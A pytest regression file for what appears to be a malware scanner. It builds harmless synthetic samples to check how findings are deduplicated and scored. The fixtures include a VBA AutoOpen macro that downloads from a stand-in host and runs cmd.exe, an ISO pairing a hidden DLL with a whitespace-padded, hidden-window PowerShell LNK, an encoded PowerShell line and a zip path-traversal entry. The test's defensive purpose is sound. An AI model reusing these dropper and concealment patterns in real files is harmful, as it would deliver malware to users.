"""Regression tests for issues found during the integration review (production registries).

Each test scans a harmless, generated sample end to end and pins one fix:

* VBA findings are reported once, on the most precise artifact, not again on
  the ``.docm`` container and its ``vbaProject.bin`` (catalog 8.7).
* Chain correlations (CMB-001) are reported once, on the outermost document.
* A PE stored as a normal ISO member is not an "embedded PE" (GEN-007/GEN-009).
* A string a container only "sees" through a stored member is reported on the
  member only (aggregate step A4b, member echo).
"""

from __future__ import annotations

from collections import Counter

import pytest
from tests.fixtures.builders import iso, lnk, ooxml, pe

from malscope.core.models import Report
from malscope.pipeline.orchestrator import ScanOptions, scan

from .test_e2e_scan import assert_counts_consistent, cfg, sample

DROPPER_MACRO = (
    "Sub AutoOpen()\n"
    '  URLDownloadToFile 0, "http://payload.example.invalid/a.exe", "a.exe", 0, 0\n'
    '  Shell "cmd.exe /c echo malscope-test", 0\n'
    "End Sub\n"
)


def _scan(tmp_path, data: bytes, name: str) -> Report:
    report = scan(sample(tmp_path, data, name), cfg(tmp_path), options=ScanOptions(kill_grace_s=1))
    assert_counts_consistent(report)
    return report


def _active(report: Report) -> list[tuple[str, str]]:
    """``(check_id, artifact display name)`` for every counted (non-suppressed) finding."""
    names = {a.id: a.name_display for a in report.artifacts}
    return [(f.check_id, names[f.artifact_id]) for f in report.findings if not f.suppressed_by]


def test_vba_findings_reported_once(tmp_path):
    data = ooxml.make_ooxml("docm", vba_modules={"Module1": DROPPER_MACRO})
    report = _scan(tmp_path, data, "dropper.docm")
    counts = Counter(cid for cid, _ in _active(report))
    for check_id in ("OFF-001", "OFF-002", "OFF-003", "OFF-004", "CMB-001"):
        assert counts[check_id] == 1, (check_id, _active(report))
    # the chain correlation sits on the outermost document
    assert ("CMB-001", "dropper.docm") in _active(report)
    assert report.scoring.final_score >= 70


def test_iso_member_pe_is_not_embedded(tmp_path):
    data = iso.make_iso(
        [
            iso.IsoFileSpec("PAYLOAD.DLL", pe.make_min_pe(dll=True), hidden=True),
            (
                "INVOICE.LNK",
                lnk.make_lnk(
                    args=" " * 300 + "-w hidden -c Write-Output malscope-test",
                    show_cmd=7,
                    icon="\\\\203.0.113.10\\icons\\pdf.ico",
                ),
            ),
        ]
    )
    report = _scan(tmp_path, data, "loader.iso")
    active = _active(report)
    root = "loader.iso"
    assert ("GEN-009", root) not in active
    assert ("GEN-007", root) not in active
    # member echo: STR-010 (UNC icon path) is not repeated on the ISO; on the LNK it is
    # suppressed by LNK-004, which reports the same UNC icon (ANL-18 containment match)
    assert [n for cid, n in active if cid == "STR-010"] == []
    assert ("LNK-004", "INVOICE.LNK") in active
    # the real chain is still detected
    assert ("CMB-003", root) in active


# --------------------------------------------------------------------------- #
# ANALYST_REVIEW (docs/review/ANALYST_REVIEW.md) regressions, det-v1.1.0
# --------------------------------------------------------------------------- #

from tests.fixtures import build_calibration as calibration  # noqa: E402
from tests.fixtures.builders import ole, text  # noqa: E402

from malscope.core.enums import CheckStatus, Severity, SkipReason, Verdict  # noqa: E402
from malscope.reporting.markdown import MarkdownReporter  # noqa: E402

#: Calibration exceptions: auto-exec corporate macro stays Suspicious (ANALYST_REVIEW §3c);
#: the BIFF XLM chain has no decompiled formulas, so S7's critical cannot apply (ANL-25).
BENIGN_ALLOWED_SUSPICIOUS = frozenset({"benign/team_macro.xlsm"})
CHAIN_BELOW_MALICIOUS = frozenset({"chains/xlm_autoopen.xls"})
SCENARIOS = calibration.scenarios()


def _scan_scenario(tmp_path, name: str) -> Report:
    return _scan(tmp_path, SCENARIOS[name](), name.rsplit("/", 1)[-1])


@pytest.mark.parametrize("name", sorted(n for n in SCENARIOS if n.startswith("benign/")))
def test_calibration_gate_benign(tmp_path, name):
    """Calibration gate (review §8): clean scenarios stay below the Suspicious band."""
    report = _scan_scenario(tmp_path, name)
    if name in BENIGN_ALLOWED_SUSPICIOUS:
        assert report.scoring.final_score < 45
    else:
        assert report.scoring.final_score < 20, _active(report)


@pytest.mark.parametrize("name", sorted(n for n in SCENARIOS if n.startswith("chains/")))
def test_calibration_gate_chains(tmp_path, name):
    """Calibration gate (review §8): malicious chains reach Malicious (>= 70)."""
    report = _scan_scenario(tmp_path, name)
    floor = 20 if name in CHAIN_BELOW_MALICIOUS else 70
    assert report.scoring.final_score >= floor, _active(report)


def test_anl02_anl08_benign_page_has_no_name_or_cdn_findings(tmp_path):
    report = _scan_scenario(tmp_path, "benign/index.html")
    ids = {cid for cid, _ in _active(report)}
    assert "GEN-001" not in ids  # script0.js is a pipeline name (ANL-02)
    htm9 = [f for f in report.findings if f.check_id == "HTM-009"]
    assert all(".js" not in e.value for f in htm9 for e in f.evidence)  # ANL-08


def test_anl03_short_powershell_stager_is_malicious(tmp_path):
    report = _scan_scenario(tmp_path, "chains/stager.ps1")
    root = next(a for a in report.artifacts if a.parent_id is None)
    assert root.real_type.value == "ps1"  # extension hint +2 (ANL-03)
    assert ("SCR-005", "stager.ps1") in _active(report)
    assert report.scoring.verdict is Verdict.MALICIOUS


def test_anl03_text_type_runs_language_independent_scr_subset(tmp_path):
    data = b"powershell.exe -NoProfile -enc VwByAGkAdABlAC0ATwB1AHQAcAB1AHQA\n"
    report = _scan(tmp_path, data, "note.fixture")
    root = next(a for a in report.artifacts if a.parent_id is None)
    assert root.real_type.value == "text"
    assert any(cid == "SCR-002" for cid, _ in _active(report))


def test_anl06_picture_rtf_has_no_decoded_blob_finding(tmp_path):
    report = _scan_scenario(tmp_path, "benign/summary_with_picture.rtf")
    assert "GEN-017" not in {cid for cid, _ in _active(report)}


def test_anl07_canonical_cmdlets_are_not_obfuscation(tmp_path):
    report = _scan_scenario(tmp_path, "benign/maintenance.ps1")
    assert "SCR-011" not in {cid for cid, _ in _active(report)}
    assert report.scoring.final_score < 20


def test_anl09_hta_own_tag_is_not_polyglot(tmp_path):
    report = _scan(tmp_path, text.make_script("hta"), "sample.hta")
    assert "GEN-007" not in {cid for cid, _ in _active(report)}


def test_anl10_encrypted_document_is_inconclusive(tmp_path):
    report = _scan(tmp_path, ole.make_ole_doc(encrypted_package=True), "encrypted.doc")
    skipped = [
        r
        for r in report.check_results
        if r.status is CheckStatus.SKIPPED and r.skip_reason is SkipReason.ENCRYPTED
    ]
    assert skipped, "dependent OFF checks must be skipped:encrypted"
    assert report.scoring.deterministic.verdict is Verdict.INCONCLUSIVE


def test_anl11_clickfix_one_critical_and_unique_floor_reason(tmp_path):
    report = _scan(tmp_path, text.make_clickfix_html(), "clickfix.html")
    crit = [f for f in report.findings if f.counts and f.severity is Severity.CRITICAL]
    assert [f.check_id for f in crit] == ["HTM-003"]
    reasons = report.scoring.deterministic.floor_reason
    assert len(reasons) == len(set(reasons)) == 1


def test_anl11_echo_suppressor_is_a_finding_id(tmp_path):
    report = _scan_scenario(tmp_path, "chains/invoice_smuggling.html")
    echoed = [
        f for f in report.findings if f.suppressed_by and f.check_id in ("GEN-017", "HTM-001")
    ]
    assert echoed and all(f.suppressed_by.startswith("F-") for f in echoed)
    assert Counter(cid for cid, _ in _active(report))["HTM-001"] == 1


def test_anl11_equation_object_reported_once(tmp_path):
    report = _scan_scenario(tmp_path, "chains/invoice_equation.rtf")
    assert [n for cid, n in _active(report) if cid == "OFF-014"] == ["invoice_equation.rtf"]
    assert "GEN-017" not in {cid for cid, _ in _active(report)}  # RTF \objdata (ANL-06)


def test_anl13_pdf_autolaunch_chain_is_critical(tmp_path):
    report = _scan_scenario(tmp_path, "chains/invoice_openaction.pdf")
    active = _active(report)
    assert ("CMB-011", "invoice_openaction.pdf") in active
    assert "GEN-001" not in {cid for cid, _ in active}  # obj1.js is synthetic (ANL-02)
    assert report.scoring.final_score >= 70


def test_anl16_no_yara_rules_is_not_a_coverage_gap(tmp_path):
    report = _scan_scenario(tmp_path, "benign/release_notes.txt")
    gen20 = [r for r in report.check_results if r.check_id == "GEN-020"]
    assert gen20 and all(r.status is CheckStatus.NOT_APPLICABLE for r in gen20)
    assert report.check_stats.skipped_total == 0


def test_anl21_markdown_shows_rationale_fp_note_and_contribution(tmp_path):
    report = _scan_scenario(tmp_path, "benign/team_macro.xlsm")
    off2 = next(f for f in report.findings if f.check_id == "OFF-002")
    assert off2.fp_note and "Workbook_Open" in off2.fp_note
    assert off2.severity_rationale and off2.severity_rationale.startswith("high")
    md = MarkdownReporter().render(report)
    assert "**FP note:**" in md and "**Base severity rationale:**" in md
    assert "`20 = 20 (rule_ref) x 1 (static-code)" in md  # score contribution line


def test_s1_s2_autoexec_macro_scores_full_rule_points(tmp_path):
    report = _scan_scenario(tmp_path, "benign/team_macro.xlsm")
    row = next(c for c in report.scoring.deterministic.contributions if c.check_id == "OFF-002")
    assert row.evidence_kind.value == "static-code" and row.points == 20  # ANL-01/15
    assert report.scoring.deterministic.version == "det-v1.1.0"


def test_s4_s9_traversal_zip_is_suspicious(tmp_path):
    from tests.fixtures.builders import zip as zb

    data = zb.make_zip([zb.ZipEntrySpec("../../Startup/malscope-test.txt", b"malscope-test")])
    report = _scan(tmp_path, data, "t.zip")
    assert ("ARC-001", "t.zip") in _active(report)
    assert report.scoring.final_score >= 20
